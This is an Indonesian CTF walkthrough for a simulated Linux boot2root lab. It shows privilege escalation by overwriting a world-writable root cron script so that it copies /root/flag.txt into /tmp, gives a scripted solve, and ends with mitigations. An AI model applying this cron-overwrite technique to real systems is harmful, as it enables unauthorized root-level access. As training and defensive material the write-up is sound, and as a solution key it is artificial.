# Walkthrough — Boot2Root Linux 1 (Simulasi Cron)

1. Jalankan simulator:

   ```bash
   python3 boot2root_sim.py
   ```

2. Audit awal di prompt `player@target:/home/player$`:

   ```
   id
   ls -la /opt/backup
   cat /etc/crontab
   ```

   Terlihat `/opt/backup/run.sh` dimiliki root dengan mode `-rwxrwxrwx` (0777), dan
   `/etc/crontab` berisi:

   ```
   * * * * * root /opt/backup/run.sh
   ```

   Artinya setiap menit root menjalankan skrip yang bisa ditulis `player`.

3. Timpa skrip dengan perintah yang menyalin flag ke lokasi yang dapat dibaca:

   ```
   echo "cp /root/flag.txt /tmp/flag_out" > /opt/backup/run.sh
   cat /opt/backup/run.sh
   sleep 60
   cat /tmp/flag_out
   ```

   `sleep 60` di simulator memicu simulasi cron root menjalankan `run.sh` sebagai root,
   sehingga `/tmp/flag_out` berisi flag `LKS{...}` dan dapat dibaca player.

4. Submit flag. Kamu juga dapat membuat skrip non-interaktif:

   ```bash
   cat > /tmp/solve.txt <<'EOF'
   echo "cp /root/flag.txt /tmp/flag_out" > /opt/backup/run.sh
   sleep 60
   cat /tmp/flag_out
   EOF
   python3 boot2root_sim.py --script /tmp/solve.txt
   ```

# Mitigasi (di dunia nyata)

- `chown root:root /opt/backup/run.sh && chmod 0755 /opt/backup/run.sh`.
- Pastikan direktori `/opt/backup` dimiliki root dan tidak writable user lain.
- Jangan menaruh skrip cron di path yang dapat dimodifikasi; gunakan manajemen konfigurasi
  dan audit integritas (AIDE) untuk mendeteksi perubahan.
